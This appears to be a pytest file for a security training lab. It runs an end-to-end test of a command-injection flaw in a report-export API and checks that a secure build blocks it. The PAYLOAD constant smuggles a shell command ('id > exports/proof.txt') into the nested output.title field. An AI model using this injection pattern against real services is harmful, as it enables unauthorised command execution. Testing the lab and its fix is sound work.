"""Lab 15 rest-report-nested-json, end to end through the NexaOps port (the gateway) with the operator's API key.

Resets the lab in vulnerable mode, checks the export feature and its schema, sends the walkthrough's nested JSON
body, downloads the file the injected command wrote (which solves the lab), then replays the payload against the
secure build and leaves the lab reset in vulnerable mode.
"""
from __future__ import annotations

from conftest import secure_then_restore

LAB = "rest-report-nested-json"
PAYLOAD = 'x"; id > exports/proof.txt; echo "'


def test_lab15_rest_report_nested_json(api, academy):
    academy.fresh(LAB)

    def export(title, fmt="text", **period):
        body = {"type": "availability", "period": {"from": "2026-11-01", "to": "2026-11-30", **period},
                "output": {"title": title, "format": fmt}}
        return api.post("/api/v2/reports", json=body)

    def download(name):
        return api.get(f"/api/v2/reports/files/{name}")

    made = export("November availability")
    assert made.status_code == 201, made.text
    report = download(made.json()["file"])
    assert report.status_code == 200 and "November availability" in report.text
    assert export("x", **{"from": "last month"}).status_code == 422
    assert api.post("/api/v2/reports", json={}, auth=False).status_code == 401
    spec = api.get("/api/openapi.json", auth=False).json()
    assert "title" in spec["paths"]["/v2/reports"]["post"]["requestBody"]["content"]["application/json"][
        "schema"]["properties"]["output"]["properties"]

    exploit = export(PAYLOAD)
    assert exploit.status_code == 201, exploit.text
    assert not academy.status(LAB)["agent_solved"]          # executed, not yet served
    files = [f["file"] for f in api.get("/api/v2/reports/files").json()["files"]]
    assert "proof.txt" in files
    served = download("proof.txt")
    assert served.status_code == 200 and "uid=10001(svc-agent)" in served.text
    academy.wait_solved(LAB, 10)

    def replay():
        blocked = export(PAYLOAD)
        assert blocked.status_code == 400 and "output.title may only contain" in blocked.json()["error"]["message"]
        assert download("proof.txt").status_code == 404

    def still_works():
        again = export("December availability", "gzip")
        assert again.status_code == 201 and again.json()["file"].endswith(".txt.gz")
        assert download(again.json()["file"]).content[:2] == b"\x1f\x8b"

    secure_then_restore(academy, LAB, replay, still_works=still_works)
